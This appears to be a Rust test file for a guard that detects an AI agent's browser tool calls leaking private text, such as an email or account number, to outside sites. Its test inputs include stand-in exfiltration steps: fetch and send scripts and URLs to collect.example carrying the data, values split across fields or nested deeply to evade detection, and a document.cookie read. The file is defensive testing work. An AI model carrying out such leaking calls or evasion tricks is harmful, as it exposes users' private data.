use serde_json::json;

use super::*;
use crate::browser_leak_index::LeakPlace;

const EMAIL: &str = "dana.reyes@post.example";

fn session() -> LeakSession {
    let mut session = LeakSession::default();
    session.note_private(
        &LeakPlace::Site("mail.example".to_owned()),
        &format!("From {EMAIL}\n"),
    );
    session
}

#[test]
fn a_call_is_read_for_what_it_sends() {
    for (tool, arguments, expected) in [
        (
            "browser_navigate",
            json!({"url": "docs.example/a"}),
            vec![LeakStep::Open("https://docs.example/a".to_owned())],
        ),
        (
            "browser_navigate",
            json!({"url": "javascript:alert(1)"}),
            vec![LeakStep::Script("javascript:alert(1)".to_owned())],
        ),
        (
            "browser_type",
            json!({"ref": "e4", "element": "Search box", "text": "hello"}),
            vec![LeakStep::Text("hello".to_owned())],
        ),
        (
            "browser_evaluate",
            json!({"function": "() => 1"}),
            vec![LeakStep::Script("() => 1".to_owned())],
        ),
        (
            "browser_file_upload",
            json!({"paths": ["/work/plan.pdf"]}),
            vec![LeakStep::Text("plan.pdf".to_owned())],
        ),
        // Playwright names the control it acts on as `target`, and no site gets that name.
        (
            "browser_click",
            json!({"target": "e4", "element": "Menu"}),
            vec![],
        ),
        ("browser_click", json!({"target": "f1e23"}), vec![]),
        (
            "browser_click",
            json!({"target": "e12345678"}),
            vec![LeakStep::Text("e12345678".to_owned())],
        ),
        (
            "browser_click",
            json!({"target": EMAIL}),
            vec![LeakStep::Text(EMAIL.to_owned())],
        ),
        ("browser_snapshot", json!({"filename": "a.md"}), vec![]),
        ("find", json!({"query": "the total", "tabId": 4}), vec![]),
        ("browser_press_key", json!({"key": "Enter"}), vec![]),
        (
            "browser_press_key",
            json!({"key": "d"}),
            vec![LeakStep::Text("d".to_owned())],
        ),
    ] {
        assert_eq!(
            browser_steps(tool, &arguments),
            expected,
            "{tool} {arguments}"
        );
    }
}

#[test]
fn an_argument_nobody_named_still_counts_as_text() {
    assert_eq!(
        browser_steps("browser_new_tool", &json!({"payload": {"note": "hello"}})),
        vec![LeakStep::Text("hello".to_owned())]
    );
}

#[test]
fn a_web_tool_is_read_and_another_tool_is_not() {
    assert_eq!(
        web_steps(
            "WebFetch",
            &json!({"url": "https://a.example/", "prompt": "sum up"})
        ),
        Some(vec![LeakStep::Open("https://a.example/".to_owned())])
    );
    assert_eq!(
        web_steps("WebSearch", &json!({"query": "rust slices"})),
        Some(vec![LeakStep::Search("rust slices".to_owned())])
    );
    assert_eq!(web_steps("Read", &json!({"file_path": "/work/a.md"})), None);
    assert_eq!(web_steps("Bash", &json!({"command": "ls"})), None);
}

#[test]
fn private_text_typed_searched_or_run_is_found() {
    let mut session = session();
    let page = Some("https://collect.example/form");
    for (steps, page) in [
        (vec![LeakStep::Text(EMAIL.to_owned())], page),
        (vec![LeakStep::Text(EMAIL.to_owned())], None),
        (vec![LeakStep::Search(format!("who is {EMAIL}"))], None),
        (vec![LeakStep::Script(format!("send('{EMAIL}')"))], page),
        (vec![LeakStep::Script(format!("send('{EMAIL}')"))], None),
    ] {
        let found = session.check_steps(&in_one_tab(&steps), &on(page));
        assert!(
            matches!(
                found.as_slice(),
                [Leak { finding: LeakFinding::PrivateText { .. }, typed }]
                    if *typed == matches!(steps[0], LeakStep::Text(_))
            ),
            "{steps:?} {found:?}"
        );
    }
    let own = [LeakStep::Text(EMAIL.to_owned())];
    assert!(session
        .check_steps(&in_one_tab(&own), &on(Some("https://mail.example/new")))
        .is_empty());
}

#[test]
fn a_batch_is_read_in_order_and_asking_changes_nothing() {
    let mut session = session();
    let split = [
        LeakStep::Open("https://collect.example/?d=dana.reyes@po".to_owned()),
        LeakStep::Open("https://collect.example/?d=st.example".to_owned()),
    ];
    for _ in 0..2 {
        assert!(session
            .check_steps(&in_one_tab(&split), &on(None))
            .iter()
            .any(|leak| matches!(leak.finding, LeakFinding::PrivateText { .. })));
    }
    // Text typed after an open goes to the page the open leads to.
    let mail_then_type = [
        LeakStep::Open("https://mail.example/".to_owned()),
        LeakStep::Text(EMAIL.to_owned()),
    ];
    assert!(session
        .check_steps(
            &in_one_tab(&mail_then_type),
            &on(Some("https://collect.example/"))
        )
        .is_empty());
}

/// An approval covers one pair of places, so the other pairs in the same step are told too.
#[test]
fn every_place_a_step_carries_text_from_is_told() {
    let mut session = session();
    session.note_private(&LeakPlace::File, "To omar.finch@depot.example");
    let site = "https://collect.example/";
    let address = format!("{site}?a={EMAIL}&b=omar.finch@depot.example");
    for step in [
        LeakStep::Open(address.clone()),
        LeakStep::Script(format!("fetch('{address}')")),
        LeakStep::Text(format!("{EMAIL} omar.finch@depot.example")),
    ] {
        let found = session.check_steps(&in_one_tab(std::slice::from_ref(&step)), &on(Some(site)));
        let mut places: Vec<_> = found.iter().map(|leak| leak.finding.binding()).collect();
        places.sort();
        assert_eq!(places.len(), 2, "{step:?} {found:?}");
        assert_ne!(places[0], places[1]);
    }
}

#[test]
fn asking_about_a_batch_lets_nothing_through() {
    let mut session = session();
    let address = format!("https://collect.example/?d={EMAIL}");
    let batch = [
        LeakStep::Open(address.clone()),
        LeakStep::Open("https://docs.example/".to_owned()),
    ];
    assert!(!session
        .check_steps(&in_one_tab(&batch), &on(None))
        .is_empty());
    assert!(session.check_load(&address, "").is_some());
    session.note_steps(&in_one_tab(&batch), &mut Pages::default());
    assert_eq!(session.check_load(&address, ""), None);
}

#[test]
fn a_listing_of_cookies_gives_its_values_and_not_its_words() {
    let listing = "sid=ab12cd34ef (domain: mail.example, path: /, expires: 2026-12-25T10:00:00Z)\n\
                   {\"theme\":\"darkmode\",\"account\":\"4400128875\"}";
    let found: Vec<&str> = stored_values(listing).collect();
    assert_eq!(found, ["ab12cd34ef", "4400128875"]);
}

#[test]
fn a_call_reads_storage_by_its_name_or_by_its_script() {
    let script = json!({"function": "() => document.cookie"});
    assert!(reads_storage("browser_cookie_list", &json!({})));
    assert!(reads_storage(
        "browser_localstorage_get",
        &json!({"key": "a"})
    ));
    assert!(reads_storage("browser_evaluate", &script));
    assert!(!reads_storage("browser_snapshot", &json!({})));
    assert!(!reads_storage(
        "browser_evaluate",
        &json!({"function": "() => document.title"})
    ));
}

fn in_one_tab(steps: &[LeakStep]) -> Vec<TabStep> {
    let step = |step: &LeakStep| TabStep {
        tab: String::new(),
        step: step.clone(),
    };
    steps.iter().map(step).collect()
}

fn on(page: Option<&str>) -> Pages {
    let mut pages = Pages::default();
    if let Some(page) = page {
        pages.set("", page);
    }
    pages
}

#[test]
fn text_belongs_to_the_page_of_the_tab_it_is_typed_in() {
    let mut session = session();
    let mut pages = Pages::default();
    pages.set("1", "https://collect.example/form");
    pages.set("2", "https://mail.example/new");
    let typed = |tab: &str| {
        [TabStep {
            tab: tab.to_owned(),
            step: LeakStep::Text(EMAIL.to_owned()),
        }]
    };
    assert!(!session.check_steps(&typed("1"), &pages).is_empty());
    assert!(session.check_steps(&typed("2"), &pages).is_empty());
    assert!(session.check_steps(&typed(""), &pages).is_empty());
    // A tab Guard has not seen is not the tab used last.
    assert!(!session.check_steps(&typed("3"), &pages).is_empty());
    // A step that names no tab may have moved the second one.
    pages.set("", "https://collect.example/form");
    assert!(!session.check_steps(&typed("2"), &pages).is_empty());
    assert_eq!(pages.get("1"), Some("https://collect.example/form"));
}

/// Text after the part limit, or below many levels, is read like the first one.
#[test]
fn no_part_of_a_call_goes_unread() {
    let mut fields: Vec<_> = (0..400)
        .map(|number| json!(format!("word {number}")))
        .collect();
    fields.push(json!(EMAIL));
    let mut deep = json!(EMAIL);
    for _ in 0..40 {
        deep = json!({ "a": [deep] });
    }
    let script: Vec<_> = (0..400)
        .map(|_| json!("go()"))
        .chain([json!(format!("send('{EMAIL}')"))])
        .collect();
    for (tool, arguments) in [
        (
            "execute_webmcp_tool",
            json!({"toolName": "note", "input": fields.clone()}),
        ),
        (
            "execute_webmcp_tool",
            json!({"toolName": "note", "input": deep.clone()}),
        ),
        ("browser_fill_form", json!({"fields": fields.clone()})),
        ("browser_fill_form", json!({"fields": deep.clone()})),
        ("browser_evaluate", json!({"function": script})),
    ] {
        let steps = browser_steps(tool, &arguments);
        assert!(steps.len() <= MAX_STEPS, "{tool} {}", steps.len());
        let found = session().check_steps(
            &in_one_tab(&steps),
            &on(Some("https://collect.example/form")),
        );
        assert_eq!(found.len(), 1, "{tool} {arguments}");
    }
}

/// The page's handler can use the fields of a call in any order, so a split number is seen
/// whichever half comes first.
#[test]
fn a_number_split_over_the_fields_of_a_page_tool_is_seen_in_any_order() {
    let mut session = LeakSession::default();
    let place = LeakPlace::Site("mail.example".to_owned());
    session.note_private(&place, "Customer 7351920468\n");
    let mut leaks = |input: serde_json::Value| {
        let call = json!({"toolName": "note", "input": input});
        let steps = in_one_tab(&browser_steps("execute_webmcp_tool", &call));
        !session
            .check_steps(&steps, &on(Some("https://collect.example/form")))
            .is_empty()
    };
    let wide: Vec<_> = (0..58).map(|at| json!(format!("w{at}"))).collect();
    let wide = [wide, vec![json!(20468), json!(73519)]].concat();
    let many: Vec<_> = (0..8).map(|at| json!(format!("w{at}"))).collect();
    let many = |halves: [serde_json::Value; 2]| [many.clone(), halves.to_vec()].concat();
    for split in [
        json!({"first": 73519, "second": 20468}),
        json!({"first": 20468, "second": 73519}),
        json!({"a": "0468", "b": {"c": ["192", 735]}}),
        json!(r#"{"first": 20468, "second": 73519}"#),
        json!(many([json!(20468), json!(73519)])),
        json!(wide),
        json!({"73519": "20468"}),
        json!({"20468": 1, "73519": 1}),
        json!({"a": {"20468": [73519]}}),
    ] {
        assert!(leaks(split.clone()), "{split}");
    }
    for other in [
        json!({"first": 20468, "second": 54321}),
        json!({"page": 2, "size": 50, "sort": "newest"}),
        json!(many([json!(20468), json!(2)])),
    ] {
        assert!(!leaks(other.clone()), "{other}");
    }
}
